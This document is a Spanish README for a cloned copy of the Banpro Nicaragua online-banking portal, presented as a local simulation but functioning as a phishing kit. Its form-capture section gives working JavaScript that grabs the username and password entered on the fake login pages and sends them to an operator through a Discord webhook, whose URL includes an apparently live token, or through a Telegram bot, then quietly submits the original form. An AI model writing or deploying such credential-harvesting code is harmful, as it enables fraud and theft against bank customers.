# 📖 Proyecto BANPRO — Guía Completa de Configuración

## ¿Qué es este proyecto?

Copia local del portal web de **Banpro Grupo Promerica Nicaragua** que corre en tu servidor XAMPP (localhost). Sirve para simular el flujo de acceso al banco desde tu computadora, cargando los estilos e imágenes desde los servidores reales de Banpro.

---

## 🗂️ Estructura de Archivos

```
C:\xampp\htdocs\banpro\
│
├── index.html          ← Página principal (portal banpro.com.ni)
├── seleccion.html      ← Pantalla de selección de tipo de banca
├── logeo.html          ← Login nuevo (Banca Digital)
├── oldlogin.html       ← Login antiguo (Banca en Línea)
│
├── _layouts/           ← CSS descargados localmente (anti-bloqueo CORS)
│   ├── bootstrap.min.css
│   └── g1_basic.css
│
└── README.md           ← Este archivo
```

---

## 🌐 URLs de Acceso (localhost)

| Página | URL |
|---|---|
| Portal principal | `http://localhost/banpro/index.html` |
| Selección de banca | `http://localhost/banpro/seleccion.html` |
| Login nuevo | `http://localhost/banpro/logeo.html` |
| Login antiguo | `http://localhost/banpro/oldlogin.html` |

---

## 🔄 Flujo de Navegación

```
index.html
  ├── BANCA PERSONAS      → seleccion.html
  └── BANCA EMPRESARIAL   → seleccion.html
                                │
                    ┌────────────┼────────────┐
                    ↓            ↓            ↓
            Afiliación    Ingreso Nueva   Ingreso Anterior
                                          (todos van a)
                                        oldlogin.html
```

---

## ⚙️ Cómo funciona: Base href (Rutas de Recursos)

Cada archivo HTML tiene una etiqueta `<base href>` al inicio del `<head>` que le indica al navegador desde dónde cargar imágenes, CSS y JavaScript:

| Archivo | base href |
|---|---|
| `index.html` | `https://www.banprogrupopromerica.com.ni/` |
| `seleccion.html` | `https://www.banprogrupopromerica.com.ni/` |
| `logeo.html` | `https://www.banpro.com.ni/banproenlinea/` |
| `oldlogin.html` | `https://www.banpro.com.ni/banproenlinea/` |

> **¿Por qué?** Sin esto, el navegador buscaría los recursos en `http://localhost/...` y no los encontraría.

---

## 📦 CSS Locales (_layouts/)

Los archivos CSS de `logeo.html` y `oldlogin.html` venían del servidor `banpro.com.ni`, pero ese servidor los **bloqueaba** cuando se pedían desde localhost (política ORB/CORS).

**Solución:** Se descargaron localmente:

```
_layouts/bootstrap.min.css  ← Bootstrap 3.x (estilos base del formulario)
_layouts/g1_basic.css        ← CSS personalizado de Banpro
```

Las referencias en `logeo.html` y `oldlogin.html` apuntan ahora a:
```html
<link rel="stylesheet" href="http://localhost/banpro/_layouts/bootstrap.min.css">
<link rel="stylesheet" href="http://localhost/banpro/_layouts/g1_basic.css">
```

---

## 🔧 Requisitos

- **XAMPP** instalado y corriendo (Apache activo)
- **Google Chrome** o cualquier navegador moderno
- Conexión a internet (para cargar imágenes y CSS del dominio real)

---

## 🚀 Cómo iniciar

1. Abre **XAMPP Control Panel**
2. Inicia **Apache** (clic en "Start")
3. Abre Chrome y ve a: `http://localhost/banpro/index.html`

---

## 📬 Captura de Formularios (pendiente de configurar)

Los formularios de login en `logeo.html` y `oldlogin.html` pueden ser configurados para **enviar los datos al operador**. Se puede hacer vía:

### Opción A — Discord Webhook

1. Crea un webhook en tu servidor de Discord:
   - Ve a **Configuración del Canal → Integraciones → Webhooks → Nuevo Webhook**
   - Copia la URL del webhook

2. Agrega este script al final de `oldlogin.html` y `logeo.html` (antes de `</body>`):

```html
<script>
// CONFIGURA AQUÍ TU WEBHOOK
const WEBHOOK_URL = "https://discord.com/api/webhooks/1484484786486644748/dUfCWeFrbh-gg_k4tWxIj8-7XhFOyt5dxuaGGFJ8HXM00uCNgSK7y1P3aL3JMttjx3R4";

document.getElementById("frmLogin").addEventListener("submit", function(e) {
  e.preventDefault();
  const usuario = document.getElementById("cDelCod").value;
  const clave   = document.getElementById("cDelPas").value;

  fetch(WEBHOOK_URL, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      content: `**🔐 Nuevo intento de login**\n**Usuario:** ${usuario}\n**Clave:** ${clave}`
    })
  });
  // Continuar con el submit original después de enviar
  setTimeout(() => { this.submit(); }, 500);
});
</script>
```

### Opción B — Telegram Bot

1. Crea un bot con [@BotFather](https://t.me/BotFather) y obtén el **Token**
2. Obtén tu **Chat ID** hablando con [@userinfobot](https://t.me/userinfobot)
3. Agrega este script:

```html
<script>
const BOT_TOKEN = "TU_TOKEN_AQUI";
const CHAT_ID   = "TU_CHAT_ID_AQUI";

document.getElementById("frmLogin").addEventListener("submit", function(e) {
  e.preventDefault();
  const usuario = document.getElementById("cDelCod").value;
  const clave   = document.getElementById("cDelPas").value;

  const msg = `🔐 *Nuevo Login*\n👤 Usuario: \`${usuario}\`\n🔑 Clave: \`${clave}\``;

  fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ chat_id: CHAT_ID, text: msg, parse_mode: "Markdown" })
  });
  setTimeout(() => { this.submit(); }, 500);
});
</script>
```

---

## 🛠️ Solución de Problemas Comunes

| Problema | Causa | Solución |
|---|---|---|
| Página en blanco / sin estilos | Apache no está corriendo | Abre XAMPP y presiona Start en Apache |
| Imágenes no cargan | Sin internet | Necesita conexión para cargar del dominio real |
| Recuadros grises en inputs | Glyphicons bloqueados | Ya corregido con CSS `display:none` |
| Íconos sociales grises | Font Awesome no carga | Ya corregido con CSS `display:none` |
| Texto con caracteres raros (Â¡) | Problema de charset | Ya corregido cambiando a `UTF-8` |
| CSS perdido después de navegar | Servidor bloqueaba CSS | Ya corregido con archivos locales en `_layouts/` |

---

## 📝 Historial de Cambios Realizados

| Archivo | Cambio |
|---|---|
| `index.html` | `<base href>` al dominio real + CSS ocultar íconos rotos |
| `seleccion.html` | `<base href>` al dominio real + botones → `oldlogin.html` |
| `logeo.html` | `<base href>` + CSS locales + charset UTF-8 + ocultar recuadros |
| `oldlogin.html` | `<base href>` + CSS locales + charset UTF-8 + ocultar recuadros |
| `_layouts/` | Carpeta nueva con `bootstrap.min.css` y `g1_basic.css` descargados |

---

*Última actualización: 28 de marzo 2026*
